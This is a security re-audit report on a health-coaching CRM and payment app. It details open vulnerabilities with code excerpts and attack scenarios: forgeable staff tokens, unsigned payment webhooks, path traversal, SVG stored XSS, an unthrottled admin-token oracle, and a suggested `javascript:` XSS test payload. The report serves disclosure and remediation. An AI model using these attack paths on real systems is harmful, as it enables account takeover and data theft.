# VSL app — Security & Code RE-AUDIT, 26 Nov 2026

- **Code audited:** production `main` = **`652b437`** of MyHealthSchool/Mhs-vsl-app (fresh read-only clone). 44 commits since the 21 Nov audit (`3e7a26d`), ~11,000 changed lines in 102 files, including today's DB restructure (migrations 0000–0012) and the funnel-comparison speed-up.
- **Live system checked (read-only):** prod app box 3.7.61.33 (SSH) and the prod Postgres (read-only session as `vsl_app`). Secrets were reported only as length / character class / "same as X", computed on the server; password checks compared hashes in memory and printed counts only.
- **Process followed:** `SECURITY-AUDIT-PROCESS` (the PDF), as a **full re-audit**:
  1. orientation (prior report, live code, change log);
  2. **nine** parallel area reviews (A auth · B core data 1 · C core data 2 + feature routers · D public funnels · E integrations/jobs/Ad Farmer · F AI assistant · G frontends · H dependencies/history/CI · **I database layer — new**), each re-checking every prior finding as FIXED / OPEN / PARTIAL and reviewing new code;
  3. adversarial verification of every **new** high finding by **two independent verifiers each** (the prior criticals/highs were verified on 21 Nov; their code is unchanged and is re-quoted in the area write-ups);
  4. dependencies, full git history, CI pipeline;
  5. live cross-checks.
- **Read-only:** nothing in code, configuration or data was changed. One unavoidable side effect: a probe from the app box to the DB host added that host's SSH fingerprint to `/home/ubuntu/.ssh/known_hosts`.

## Verdict

**The app is NOT safe to keep running as it stands — and it is in a worse position than on 21 Nov.**

- **None of the 21 Nov findings is fixed.** Of ~90 prior findings, **0 are fixed, 2 are partly fixed** (C2-2 approved-sale wipe; FUN-8 SPL ₹1 default), all others are **open**, including all three criticals and all eight highs. None of the 44 commits since then is a security fix.
- The three critical configuration/code issues are **still live** (checked on the server today): the staff signing secret is still **6 digits**, the Razorpay webhook secret is still **empty** in all four backends, and the payment-status path traversal code is byte-for-byte unchanged.
- **A new critical was found live:** **every one of the 37 staff accounts — including both admins and both managers — still has the same 6-digit default password**, and that password is written in two import scripts in git history.
- Two **new high** findings (super-admin password guessable without limit; managers can read anyone's Google Meet recordings).

**Act on the four criticals first** — two of them (LIVE-N26-1 and C1) are pure configuration and can be closed today without a deploy.

| Severity | Open after this re-audit | of which new |
|---|---|---|
| Critical | **4** (C1, C2, C3, LIVE-N26-1) | 1 |
| High | **10** (H1–H8 + A-N26-1 + E-N26-1) | 2 |
| Medium | ~37 | 8 |
| Low | ~60 | ~30 |

---

## Critical — act today

### LIVE-N26-1 (NEW) — All 37 staff accounts share one 6-digit default password that is stored in git

**What's wrong**
- `admin-backend/scripts/mhs-merge.mjs:28` and `admin-backend/scripts/mhs-import2.mjs:33` (git-tracked, also stated in the `mhs-import2.mjs` header comment) define `NEW_USER_PASSWORD` — **6 characters, all digits** (value deliberately not reproduced here).
- **Live check (read-only, hashes compared in memory, counts only):** the password hash of **all 37 of 37** users verifies against that value — 2 admin, 2 manager, 17 health coaches (+4 switched off), 6 telecallers (+5 switched off), 1 RB viewer. Each user has its own salt (37 distinct hashes), so every account was individually set to the same value and nobody ever changed it. Sanity checks: the same value + "x" matches 0 accounts; `000000` matches 0.

**Code** — `admin-backend/scripts/mhs-merge.mjs:284-295`:
```js
      const email = name.toLowerCase().replace(/[^a-z]/g, '') + '@mhs.local'
      const { salt, hash } = hashPassword(NEW_USER_PASSWORD)
      ...
      console.log(`[commit] created coach ${name} → #${ins.rows[0].id} (${email} / ${NEW_USER_PASSWORD})`)
```
`admin-backend/src/routes/admin.js:171-179` (staff login — the only check):
```js
      `SELECT id, name, phone, email, role, pass_salt, pass_hash FROM users
  ...
  const hash = crypto.scryptSync(password, u.pass_salt, 64).toString('hex')
  if (hash !== u.pass_hash) { auditStaffLogin(req, { user: u, ident, ok: false, reason: 'wrong password' }); return res.status(401).json({ error: 'invalid email or password' }) }
```

**Scenario**
- Any staff member (they all received this password), anyone who has ever had access to the repository, or anyone who guesses it (10⁶ values; the phone-login limiter is bypassable — H5) signs in **as any other user, including an admin or manager**, using that person's e-mail or phone. As an admin they reset passwords, export every lead, approve conversions and so on.

**Fix**
1. **Now:** set a new, unique password for every account — the 2 admins and 2 managers first, then everyone else, including the 9 switched-off accounts. New values go straight into the password manager / to each person privately; never into a file or chat.
2. **Code:** force a password change on first sign-in after an admin sets or resets a password; raise the minimum length to 12 (AUTH-11); remove the default password from the scripts and purge it from history (or treat it as burned).

### C1 — Staff signing secret is 6 digits → forge any staff/manager token (OPEN, live)
Live today: `STAFF_TOKEN_SECRET` = length 6, digits only, and equal to `VSL_ADMIN_TOKEN_SECRET`. Code unchanged: `config.js:90` falls back to `ADMIN_TOKEN`, no minimum length, no expiry, no constant-time compare; `/api/admin/me` and `/af/api/session` still skip all rate limiting. Full code and fix: Appendix B-A (C1) and the 21 Nov report.

### C2 — Razorpay webhook accepts unsigned events (OPEN, live)
Live today: `RAZORPAY_WEBHOOK_SECRET` is **empty in all four backends**. The code still skips verification when the secret is empty (`199-funnel-backend/src/routes/payment.js:365 if (secret) {`, same in funnel :345 / funnel2 :321) and never re-fetches the payment from Razorpay. New consequence found this round: D-N26-1 — a forged `payment.authorized` event makes the server send a live-key request to a Razorpay path of the attacker's choosing. Details: Appendix B-D.

### C3 — `/api/payment/status/:phone?order=` path traversal into the Razorpay API (OPEN)
`routes/payment.js:515` → `lib/razorpay.js:101` unchanged in all three funnel backends (`fetch(\`https://api.razorpay.com/v1/orders/${orderId}/payments\`, …)`), no format check. Free paid bookings and other payers' e-mails, with no login. Details: Appendix B-D.

---

## High

| ID | Finding | Status | Where |
|---|---|---|---|
| H1 | `/api/payment/verify` not bound to phone/amount — one real payment marks unlimited phones paid (₹1 path remains when `SQUEEZE_TEST_PRICE_PAISE` is set) | **OPEN** | B-D |
| H2 / MEDIA-1 | Public funnel `/media/:id` serves private staff files (selfies, chat, Pay Support screenshots), sequential ids, any content type | **OPEN** (+D-N26-5) | B-D, B-H |
| H3 | Page grants enforced only in the browser — every manager / assistant manager / team leader / staff "admin" has the full admin API (incl. the new "It's mine" approvals) | **OPEN** | B-A, B-B, B-C |
| H4 | Staff tokens never expire or get revoked | **OPEN** | B-A |
| H5 | Phone-login limiter bypass | **OPEN** — now combined with LIVE-N26-1 | B-A |
| H6 | Any setter/coach can mark any lead converted or wipe its coach form | **OPEN, worse** — it also erases sales that were approved and locked since 23 Nov | B-A, B-B |
| H7 | Ad Farmer `/af/api/*` accepts any staff token (and `/af/api/session` is a silent ADMIN_TOKEN guessing oracle — see A-N26-1) | **OPEN** | B-E |
| H8 | Disguised "PDF" (HTML/SVG) attachment → stored XSS → token theft; Pay Support's "images only" check is bypassed by `image/svg+xml` | **OPEN** | B-C, B-E, B-G |
| **A-N26-1** (new) | **Super-admin password (`ADMIN_TOKEN`) can be guessed without any limit** via `GET /api/admin/me` (exempt from every limiter, `index.js:155`) **and** silently via `GET /af/api/session` (no limiter, no audit row, `adfarmer/app.js:478`); plain `===` compare, no delay; a hit = full super-admin. Live: 13 chars containing lower, upper, digit and symbol — infeasible if random, realistic (days–months) if human-chosen; every `/me` miss also writes an audit row (DB-fill). | **Verified high by 2/2** (conditional on the token being human-chosen) | B-A, App. A |
| **E-N26-1** (new; = C-N26-1) | **Any manager-level user can read any Workspace user's recorded Google Meet meetings**: `PUT /api/admin/meet/accounts/:userId` accepts any `@myheathschool.net` mailbox (`meet.js:26-32,69-88`, `google-meet.js:98-107`); the Meet job then lists that mailbox's recorded meetings (participants) via domain-wide delegation, `POST /meet/recordings/:id/assign` copies a recording to S3 and `GET /meet/lead/:phone` returns a 3-hour signed link. Reaches data outside the CRM (CEO/HR meetings); not closed by fixing H3. | **Confirmed by 2/2; severity split (high / medium) → rated HIGH** (team leaders, the most numerous elevated role, can do it; it is only "medium" if no leadership/HR meeting is ever recorded) | B-C, B-E, App. A |

---

## Prior findings — re-check summary (every finding is in Appendix B with code)

| Area | Prior findings | Fixed | Partial | Open |
|---|---|---|---|---|
| A — auth, sessions, access (incl. C1, H3–H6, AUTH-*) | 15 | 0 | 0 | 15 |
| B — core data layer 1 (B1-*) | 11 | 0 | 0 | 11 |
| C — core data layer 2 + routers (C2-*, H8) | 11 | 0 | **1** (C2-2: an *approved* sale can no longer be wiped/reverted by a coach; a *pending* one can still be pushed through revert → mark done and then appears in no approver list) | 10 |
| D — public funnels (C2, C3, H1, H2, FUN-*) | 14 | 0 | **1** (FUN-8: SPL ₹1 default removed; Host-based pricing and the squeeze ₹1 switch remain) | 13 |
| E — integrations, jobs, Ad Farmer (E-*, H7) | 10 | 0 | 0 | 10 |
| F — AI assistant (AIBOT-*) | 8 | 0 | 0 | 8 (still running on 127.0.0.1:8000) |
| G — frontends (FE-*) | 9 | 0 | 0 | 9 (FE-6 slightly worse: onboarding details now kept in localStorage) |
| H — dependencies, history, CI, nginx | 11 | 0 | 0 | 11 |
| I — DB infra items | 2 | 0 | 0 | 1 open (no TLS) + 1 unchanged (role is least-privilege) |
| **Total** (some IDs appear in two areas) | **~90** | **0** | **2** | **all others** |

Changes of rating this round: C2-6 (coaches read every coach's appointments) **raised to medium** — it now also returns patients' address and medical history (onboarding details).

---

## New findings (this round) — besides the criticals/highs above

**Medium**
- **C-N26-2** — The new "EMI denied" approval block checks only the latest Pay Support request; re-sending with a changed amount (or any staff filing a new one, C2-11) clears the denial, then a bulk approve approves the denied EMI. `admin.js:13052-13062`, `paysupport.js:193-196`.
- **D-N26-1** — While C2 is open, a forged `payment.authorized` webhook makes the server POST with the live key to an attacker-chosen Razorpay path (`payment.js:284` → `razorpay.js:74`); whether this can issue refunds is unconfirmed.
- **G-N26-1** — Marketing Board "Leads" view adds a second clickable `landing_page_url` link with no scheme check (`adfarmer/views/MarketingBoard.jsx:901-905`) — same as FE-1; fix both.
- **H-N26-1** — All four backends lock `multer 1.4.5-lts.1` (11 DoS advisories, 10 high) that `npm audit` misses because of the `-lts.1` tag; reachable by any signed-in staff via the upload routes.
- **H-N26-2** — Import scripts create `<name>@mhs.local` coach accounts with the default password and print it (`mhs-merge.mjs:284-295`). Live: 4 such accounts exist, all on the default password, 1 enabled. (The wider problem is LIVE-N26-1.)
- **I-N26-1** — Since today's migrations 0004/0008, deleting a lead also deletes its history in 11–12 tables, and `POST /leads/delete` is open to every elevated role (H3) and to anyone holding `ADMIN_TOKEN`. There is no soft delete, **WAL archiving / point-in-time recovery is off on the server (live)** and DB backups are unconfirmed — so a malicious or mistaken bulk delete is unrecoverable. (The cascade itself was the user's decision; the risk is who can trigger it.)
- **C2-6 re-rated** (see above).

**Low** (details in Appendix B): A-N26-2 (`/api/converted/v1` on the caller-keyed limiter, full read per request), A-N26-3 (role/page changes take up to 30 s); B-N26-1 (approved lead claim replays `onlinePaid:true` → paid without payment id), B-N26-2 (coaches can file "It's mine" claims); C-N26-3 (coach form accepts any status, e.g. "refunded", unchecked amount/date); D-N26-2 = H-N26-4 (SPL admin login limiter keys on nginx's IP → anyone can lock the admin out), D-N26-3 (SPL admin tokens verify when no password is set), D-N26-4 (SPL live-visitor counter inflatable), D-N26-5 (funnel `/media` serves HTML/SVG publicly — closed by the H2 fix); E-N26-2 (unused `calendar.events` scope), E-N26-3 (SMS sync can empty the `sms_*` mirror; not transactional), E-N26-4 (patient phone in S3 keys / signed links), E-N26-5 (stored Razorpay ids put unchecked into the URL — C3 pattern); F-N26-1…7 (AI assistant: whole-row SQL guard bypass exposes password hashes, self-join bypass, missing blocked functions, health 503 fails deploys, **real customer phones and order ids in a test fixture — confirmed live: both phones are real leads, both order ids real payments**, export memory, DNS rebinding — all reachable only from the box itself today); G-N26-2 (CSV exports don't neutralise formulas), G-N26-3 (public upload template lists 15 coach names); H-N26-3 (migrate step runs during live traffic with no statement timeout/backup and always passes `--production`; note: migrations 0003–0012 do set `lock_timeout 5s`, 0001–0002 do not), I-N26-2 (meet_recordings has a SET NULL and a CASCADE key — live trigger order makes SET NULL win today, by name order only), I-N26-3 (pool sizes can exceed the 40-connection role limit; no statement timeout), I-N26-4 (`rejectUnauthorized:false` when SSL is enabled), I-N26-5 (retry of ECONNRESET/ETIMEDOUT can double-run a committed write), I-N26-6 (= H-N26-3), I-N26-7 (`people` keeps name/e-mail/phone after a lead is deleted), I-N26-8 (rule-break log uses one hot row per value; live today: only `meet_recordings.status='processing'` logged, 3 hits — the soft rule's list misses that status), I-N26-9 (`manager_id` derived from self-editable names; unused yet), I-N26-10 (`revenueSql` casts free-text amounts; one odd value breaks the Comparing report — pre-existing).

---

## Live system and shared infrastructure (step 5) — checked today

| Fact (read-only) | Today | 21 Nov | Status |
|---|---|---|---|
| All 37 staff passwords = the default in git | **37/37** | not checked | **NEW CRITICAL** |
| `STAFF_TOKEN_SECRET` | 6 digits, = `VSL_ADMIN_TOKEN_SECRET` | same | OPEN (C1) |
| `RAZORPAY_WEBHOOK_SECRET` | empty in all 4 backends | same | OPEN (C2) |
| `ADMIN_TOKEN` | 13 chars (lower+upper+digit+symbol), identical in all 4 backends incl. public funnels | same | OPEN |
| `WATI_WEBHOOK_SECRET` / `SMARTFLO_WEBHOOK_SECRET` | not set / not set (allow-list set) | same | OPEN |
| App ↔ DB TLS — *shared infra* | Postgres `ssl=off`; 13/13 `vsl_app` sessions unencrypted; no `sslmode` | same | OPEN |
| **Point-in-time recovery** — *shared infra* | `archive_mode=off`, 0 WAL files archived | not checked | **NEW: no PITR** |
| DB backups | none on the app box; DB host not reachable (no access) | unconfirmed | **UNCONFIRMED** |
| `vsl_app` role | not superuser / createrole / createdb / bypassrls; limit 40; PUBLIC has no CONNECT/CREATE | same | OK |
| `ubuntu` sudo / keys — *shared infra* | NOPASSWD ALL; 4 keys incl. `github-actions-prod-sms-crm` | same | OPEN |
| sshd | password + keyboard-interactive off; root key-only | same | OK |
| Ports from outside | 22, 80, 443 only (SSH only from the allowed IP) | same | OK |
| Security headers (admin, consult, doctorfarmer.org, 1to1consult, guide, staging admin) | none of HSTS/CSP/X-Frame/nosniff; nginx version shown | same | OPEN |
| `vsl-aibot-api` | running, 127.0.0.1:8000, no nginx route | running | OPEN (low) |
| `.env` file permissions | 600 | — | OK |
| GitHub repo | private (API 404 without login) | unconfirmed | OK; branch protection still unconfirmed |
| Secrets in git history (351 commits, all refs) | no keys/tokens; **one default password (LIVE-N26-1)** | "none" | prior scan missed it |

### Not confirmed in this re-audit — still to check separately
1. **DB backups** on the DB host 172.31.9.159 (and whether a restore was ever tested). With PITR off this is now the single most important unknown, especially since a lead delete now cascades.
2. **GitHub settings:** branch protection on `main`, fork-PR workflow policy, runner groups (decides CI-1). `gh`/the GitHub connector were not available.
3. **FE-1 / G-N26-1 in a real browser:** does a `javascript:` `landing_page_url` opened with `target=_blank rel=noopener` run, and can it read the admin's localStorage? The built-in browser blocks automated popups and `javascript:` navigations, so the test was inconclusive. Test: put `javascript:alert(localStorage.length)` as a test lead's landing page on **staging** and click the link in Chrome.
4. **aibot Python dependencies** (`pip-audit` unavailable).
5. **Prod nginx** for the admin/funnel hosts (not in the repo): any `limit_req` on `/api/admin/me` / `/af/api/session`, and the aibot locations.
6. Whether the Workspace delegation actually grants the scopes in `MEET_SCOPES`, and whether leadership/HR record Meet calls (decides E-N26-1 high vs medium).

---

## Order of work

1. **Today — configuration only, no deploy:**
   - Reset every staff password (admins and managers first) — LIVE-N26-1.
   - Set `STAFF_TOKEN_SECRET` to a 64-character random value — C1 (everyone signs in again once).
   - Create the Razorpay webhook secret and set it in all four backends — C2.
   - Rotate `ADMIN_TOKEN` to 32+ random characters and remove it from the funnel `.env` files — A-N26-1 / FUN-10.
   - Set `WATI_WEBHOOK_SECRET`.
   - Generate every new value straight into the password manager.
2. **This week — code:** C3 order-id validation; rate-limit failed tokens on `/me` and `/af/api/session`; H1, H2, H3 (server-side page grants — also closes most of E-N26-1's and I-N26-1's reach), H4 (expiry + token version), H5, H6, H7, H8; restrict `/meet/accounts` to coach mailboxes; restrict `/leads/delete` to the super admin (or soft delete).
3. **Infrastructure:** confirm DB backups + a restore test; turn on WAL archiving (PITR); DB TLS; remove the SMS-CRM CI key from `ubuntu`; security headers in nginx.
4. **Next:** the mediums, then the lows (Appendix B), and the unconfirmed list above.

When fixes are reported done, run the next **full** re-audit against the new code (fixed / open / partial per finding + new code), as the process requires.

---

# Appendix A — Adversarial verification (this round)

| Finding | Verifier 1 | Verifier 2 | Result |
|---|---|---|---|
| A-N26-1 ADMIN_TOKEN guessable without limit | CONFIRMED high (conditional on entropy). Found the second oracle `GET /af/api/session` (`adfarmer/app.js:478`, `auth.js:199`), no limiter, no audit row; plain `token === config.adminToken` (`admin.js:229`); success = super-admin incl. act-as; if `STAFF_TOKEN_SECRET` were unset the token would also forge staff tokens (`config.js:90`). | CONFIRMED. Sign-in sends the typed password as the bearer (`Admin.jsx:849-851`); limiter skip `index.js:155`; funnels mount no admin router (no third oracle); SPL mixes ADMIN_TOKEN with its own secret (no oracle); random 13 chars ≈ 2×10²³ → infeasible, human password 10⁸–10¹⁰ candidates → ~1 day–4 months at ~1,000/s; audit-row DB-fill is a real medium on its own. | **HIGH** (2/2), conditional on the token being human-chosen; fix must cover `/af/api/session` too |
| E-N26-1 / C-N26-1 Meet account linking | CONFIRMED **high**: callers = super admin + 4 elevated roles (`admin.js:242`, `meet.js:27`); `checkAccount` only checks the domain and that a token can be issued (`google-meet.js:98-107`); `listConferences` lists every conference the mailbox hosted (`google-meet.js:164-165`), unmatched rows show participant names; assign copies to S3 (`meet.js:166-170`, `meet-recordings.js:96-114`), signed link via `GET /meet/lead/:phone` (`meet-recordings.js:293`); transcript needs the `appointfix` grant. Extra: `POST /meet/accounts/:id/test` lets the same roles probe whether any mailbox exists. | CONFIRMED, **downgrade to medium**: only recorded meetings the target hosted; unmatched rows show times + participant names only; 30-day window only on the first pass after a restart (prod restarts on every deploy), then 2 days; every step audited; would be high if leadership/HR record meetings they host. | Confirmed 2/2; **rated HIGH** (lead auditor: team leaders can reach data outside the CRM; meets the "serious, concretely exploitable, smaller blast radius" definition) |

The prior critical/high findings were adversarially verified on 21 Nov (that report's Appendix A). This round the area reviewers re-quoted their current code; the responsible code is unchanged (byte-for-byte for the payment code), and C1/C2 were re-confirmed live, so the 21 Nov verification stands.

---

# Appendix C — Live checks (raw table)


Prod app box 3.7.61.33 (read-only SSH as ubuntu) and the prod Postgres 172.31.9.159 (read-only session as vsl_app).
Secrets were never printed: only length, character class, and equality computed on the server.

| Check | Result 26 Nov | 21 Nov | Status |
|---|---|---|---|
| STAFF_TOKEN_SECRET (admin .env) | length 6, digits only | 6 digits | **OPEN (C1)** |
| STAFF_TOKEN_SECRET == VSL_ADMIN_TOKEN_SECRET | true | true | open |
| RAZORPAY_WEBHOOK_SECRET | EMPTY in all 4 backends | empty in all 4 | **OPEN (C2, config)** |
| ADMIN_TOKEN | length 13, identical in all 4 backends (incl. 3 public funnels) | same | OPEN |
| WATI_WEBHOOK_SECRET | not set in any backend | not set | OPEN (FUN-7 live) |
| SMARTFLO_WEBHOOK_SECRET | not set; SMARTFLO_ALLOW_IPS set (admin) | same | OPEN (low) |
| DATABASE_URL sslmode / DATABASE_SSL | no sslmode in any; DATABASE_SSL = 5 chars (false) | same | OPEN |
| Postgres `ssl` | off; 13/13 vsl_app sessions unencrypted | off | OPEN (shared infra) |
| WAL archiving / PITR | archive_mode off, 0 archived | not checked | NEW fact: no point-in-time recovery on the server |
| DB backups | no dump/backup job on the app box; DB host 172.31.9.159 not reachable (app box → DB host ssh exit 255; no AWS CLI) | unconfirmed | **UNCONFIRMED** |
| vsl_app role | not super/createrole/createdb/bypassrls; conn limit 40 | same | OK |
| RLS | 0 tables | 0 | info |
| PUBLIC privileges on DB / public schema | no CONNECT, no CREATE | — | OK |
| .env file permissions | 600 ubuntu (all 5) | — | OK |
| ubuntu sudo | (ALL) NOPASSWD: ALL | same | OPEN (shared infra) |
| ubuntu authorized_keys | 4: mhs-prod-key, github-actions-prod-sms-crm, mhs-key ×2 | 4 incl. sms-crm | OPEN (shared infra) |
| sshd | password + kbd-interactive off; permitrootlogin without-password | same | OK / info |
| ufw | inactive | inactive | low (SG protects) |
| Ports reachable from outside | 22, 80, 443 only (from the allowed IP; SSH times out from other IPs) | 8802/8801/… closed | OK |
| vsl-aibot-api | online, listens 127.0.0.1:8000; no nginx site references 8000 | running | OPEN (low) |
| Security headers (admin, consult, doctorfarmer.org, 1to1consult, guide, staging admin) | no HSTS, CSP, X-Frame-Options, X-Content-Type-Options; `Server: nginx/1.24.0 (Ubuntu)` shown | same | OPEN |
| GitHub repo MyHealthSchool/Mhs-vsl-app | API 404 without login → private (or hidden) | unconfirmed | private (branch protection still unconfirmed — no gh/API token) |

## Additional live checks (verification phase, read-only session, counts only)

| Check | Result |
|---|---|
| ADMIN_TOKEN character classes | 13 chars; has lower, upper, digit AND symbol (strong if random; unknown whether human-chosen) |
| **Staff passwords vs the default import password in `admin-backend/scripts/mhs-merge.mjs` / `mhs-import2.mjs` (git-tracked, 6 digits)** | **ALL 37 of 37 users match it** (2 admin, 2 manager, 17+4 OFF health coaches, 6+5 OFF telecallers, 1 rb_viewer). 37 distinct salts/hashes → each account was individually set to the same value. Sanity: default+"x" → 0 matches, "000000" → 0. Value never printed. → **NEW CRITICAL (LIVE-N26-1)** |
| `@mhs.local` import accounts | 4 exist, all 4 on the default password, 1 enabled |
| aibot test fixture `tests/test_regenerate_schema_snapshot.py` | its 2 phone numbers are real leads; its 2 Razorpay order ids are real payments → real customer data in the repo (F-N26-5 confirmed) |
| meet_recordings FK trigger order on prod | the two SET NULL triggers (…6295/6296) sort before the two CASCADE ones (…6458/6459) → today a lead delete keeps the recordings with NULL links (I-N26-2: works by trigger-name order only) |
| data_rule_breaks since the deploy | 1 value: meet_recordings.status = 'processing' (3 hits) — soft rule list misses that status; nothing blocked |
| leads with funnel 'free' | 0 (I-N26-8's "every free registration logs" not happening today) |

Deviation from read-only: the probe `ssh 172.31.9.159` from the app box added one line (the DB host's ED25519 fingerprint) to /home/ubuntu/.ssh/known_hosts. No other change.

---

# Appendix B — Area write-ups (every prior finding re-checked + new findings, with code, scenario and fix)


## B-A. A — Authentication, sessions and access control

## Area A — Authentication, sessions, access control (re-audit, main @ 652b437)

Reviewer: area A. Static read of the read-only clone only. Nothing was run, no network, no DB.
Paths are relative to `admin-backend/src/` unless stated.

**Headline:** none of the area-A fixes from the 21 Nov audit has landed in code. The auth core
(`staffToken`, `verifyStaffToken`, `staffLogin`, the auth middleware, `ELEVATED_ROLES`,
`userAccess`, the limiters in `index.js`, `config.js`) is byte-for-byte the same as at `3e7a26d`
apart from line shifts. `git diff 3e7a26d main -- admin-backend/src/config.js` is empty, and the
`index.js` diff only adds the converted-leads router and new background jobs.

### Files read

Read completely:
- `index.js` (607 lines)
- `config.js` (109)
- `routes/external.js` (224)
- `routes/converted-api.js` (136, new since 3e7a26d)
- `routes/report-sheet.js` (36)
- `routes/nadi.js` (144)
- `routes/mcp.js` (179)
- `routes/mcp-oauth.js` (215)
- `routes/mcp-tools.js` (796)
- `routes/push.js` (44)
- `lib/push.js` (175)
- `routes/meet.js` (195, new; access-control check only)

Read in part, all auth-relevant sections:
- `routes/admin.js`:
  - 1–520: imports, tokens, `staffLogin`, act-as, middleware, `STAFF_ALLOW`, `userAccess`, `RB_VIEWER_ALLOW`, `/me*`.
  - 2756–2800: GET `/leads`.
  - 3082–3402: users CRUD, `/leads/:phone/hc`, `/leads/:phone/converted`.
  - 4013–4042: POST `/caller/lead`.
  - 5413–5445: `/caller/claim-mine`.
  - 7463–7520: `/lead-forms`, `/scripts`, `/holidays`.
  - 11145–11160: `/hc-live`.
  - 13096–13115: `/conversions/details`, `/conversions/reject`.
  - 13600–13625: tactical tasks.
  - 13975–13998: `superAdminOnly`.
  - I also grepped every `req.pages`, `isManager`, `superAdminOnly`, `ELEVATED_ROLES` and `MANAGER_ROLES` use, and every `adminRouter.<verb>(` added in `git diff 3e7a26d main`.
- `lib/audit.js`: 360–383 and 505–520 (`auditAdminLoginFailed`, `canViewAudit`, `afActor`).
- `adfarmer/auth.js`: 190–205 (`verifyVslToken`).
- `adfarmer/app.js`: 440–500 and 600–640 (`vslAuthOk`, `/api/session`, the `/api` gate).
- `routes/call-audit.js`: router gate (lines 20–30).
- `admin-frontend/src/admin/Admin.jsx`: line 903 (super-admin sign-in label).

No real credentials were found in any file read. The only `.env*` file in the clone is
`aibot-backend/.env.example`, which is outside this area and was not opened.
`LEAD_ALERT_PHONE` has a default phone number in `config.js:76`; that is not a credential.

---

### Prior findings re-check

| ID | Old severity | Status | Evidence (current code) |
|---|---|---|---|
| **C1**: staff token secret weak / forgeable | Critical | **OPEN (code side)**. The live value could not be checked. | The code still accepts a secret of any length and falls back to `ADMIN_TOKEN`. It has no start-up length check, no expiry or version, and the comparison is not constant-time. The unthrottled online oracles are unchanged. Details below. |
| **H3 / AUTH-1**: page grants not enforced server-side; elevated roles get the full admin API | High | **OPEN** | `admin.js:242` still elevates. `/users` GET/POST/PUT/DELETE and `/users/:id/enabled` and `/photo` (`admin.js:3155–3317`) have no role, page or `isManager` check. `req.pages` is still never read by any handler in `admin.js` (the only reads are assignments at 217 and 239). New routers `call-audit.js` and `meet.js` do check grants, but the core admin routes do not. |
| **H4 / AUTH-2**: tokens never expire or get revoked; disabled and deleted users keep access | High | **OPEN** | `admin.js:149–159` is unchanged. Neither the middleware (`admin.js:227–245`) nor `staffLogin` (`admin.js:164–182`) reads `users.enabled`. |
| **H5 / AUTH-3**: login limiter bypass for phone logins | High | **OPEN** | The limiter key (`index.js:104–109`) is still the raw identifier. The lookup still strips non-digits (`admin.js:175`). There is still no IP-wide budget. |
| **H6 / AUTH-4**: any setter or coach can set `/converted` and `/hc` on any lead | High | **OPEN**. The change since the last audit is cosmetic only. | Both routes are still in `STAFF_ALLOW` (`admin.js:270–271`) and have no owner or role check (`admin.js:3320–3402`). `/hc` now keeps only `hc_data.form_extra`. Every other key (status, payment_date, paid_amount, conv_pending, conv_approved_at, payments, onboard…) is still wiped. |
| **AUTH-5 / V2#6**: any staff can GET `/leads` unbounded | Medium | **OPEN** | `STAFF_ALLOW` `/^\/leads$/` (`admin.js:269`). There is no `req.role`, `req.userId` or `ownerIdsOf` reference anywhere in the handler (`admin.js:2757–3013`; grep finds 0 hits). |
| **AUTH-6**: forged staff ids can lock a user out of the rate limiter | Medium | **OPEN** | `index.js:118–126` still builds the key from the unverified id. |
| **AUTH-7**: MCP OAuth open client registration, client not named on the authorize page, refresh tokens not rotated | Medium | **OPEN** | `mcp-oauth.js:101–113`, `PAGE` at 115–132 and 205–212 are unchanged. The OAuth router is still mounted without a limiter (`index.js:192`). |
| **AUTH-8**: MCP `query_table` exposes the VAPID private key and push subscriptions | Medium | **OPEN** | `BLOCK_TABLES` and `BLOCK_COL` are unchanged (`mcp-tools.js:561–562`). The VAPID key is still in `settings` (`lib/push.js:44, 53`). `TABLE_NOTES` still says "settings: no credentials are stored here" (`mcp-tools.js:578`). |
| **AUTH-9**: comparisons are not constant-time | Low | **OPEN** | See `admin.js:158`, `179` and `229`; `lib/audit.js:518`; `adfarmer/auth.js` (the `m[2] === expected` line). |
| **AUTH-10**: staff tokens fall back to `ADMIN_TOKEN`; the super-admin token is shared | Low | **OPEN** | `config.js:90` is unchanged. |
| **AUTH-11**: minimum password length is 4 | Low | **OPEN** | See `admin.js:456`, `3190` and `3229`. |
| **AUTH-12**: MCP batch not capped; external limiter key chosen by the attacker | Low | **OPEN, and wider**: the new `/api/converted/v1` sits behind the same limiter | `mcp.js:168–169`; `index.js:177`. `index.js:184` mounts `convertedApiRouter` on the same `externalLimiter`. |
| **V2#7**: POST `/caller/lead` takes over an existing lead | Medium | **OPEN**. It now also bypasses the newer Lead-Claims approval flow. | `admin.js:4013–4042`. Details below. |
| **H7 / V2#8**: Ad Farmer `/af/api/*` accepts any staff token (area E; re-checked because it is the second C1 oracle) | High | **OPEN** | `adfarmer/app.js:478–479` and 634–637 are unchanged. `verifyVslToken` is a signature check only. |

Counts: 15 prior items re-checked: **15 OPEN, 0 FIXED, 0 PARTIAL**. The `/hc` `form_extra` change does not
narrow the exploit in any meaningful way, so H6 is OPEN rather than PARTIAL.

#### Evidence detail

**C1: code side still open.** `config.js:86–90`:
```js
  adminToken,
  // Secret used to SIGN staff session tokens. Defaults to adminToken for backward
  // compatibility, but set STAFF_TOKEN_SECRET to a long random value to decouple
  // staff-token signing from the admin master key (recommended).
  staffTokenSecret: process.env.STAFF_TOKEN_SECRET || adminToken,
```
`requireAdminToken()` (`config.js:26–30`) checks only that `ADMIN_TOKEN` is set: `if (!token) throw …`.
Neither secret has a length check. `admin.js:149–159`:
```js
function staffToken(id) {
  const body = `staff.${id}`
  const sig = crypto.createHmac('sha256', config.staffTokenSecret).update(body).digest('hex').slice(0, 32)
  return `${body}.${sig}`
}
function verifyStaffToken(token) {
  const m = /^staff\.(\d+)\.([a-f0-9]{32})$/.exec(token || '')
  if (!m) return null
  const expected = crypto.createHmac('sha256', config.staffTokenSecret).update(`staff.${m[1]}`).digest('hex').slice(0, 32)
  return m[2] === expected ? { id: Number(m[1]) } : null
}
```
- **If the secret is still 6 digits:** C1 holds exactly as reported. Any staff member can recover the secret offline from their own token in under a second. With no account, an attacker can guess online through `/api/admin/me`, which is exempt from the limiter (`index.js:155`: `skip: (req) => /^\/api\/admin\/me(\?|$)/.test(req.originalUrl || '')`), or through `/af/api/session` (`adfarmer/app.js:478`). After that they can forge a manager id, which gets the full admin API (H3).
- **If the secret is 32+ random bytes:** forging is infeasible. H3, H4 and H5 are unaffected either way.
- The code does not refuse a weak secret.

**H6.** `admin.js:3336–3343`, `/leads/:phone/hc`:
```js
    await query(
      `UPDATE leads
          SET name = COALESCE(NULLIF($2, ''), name),
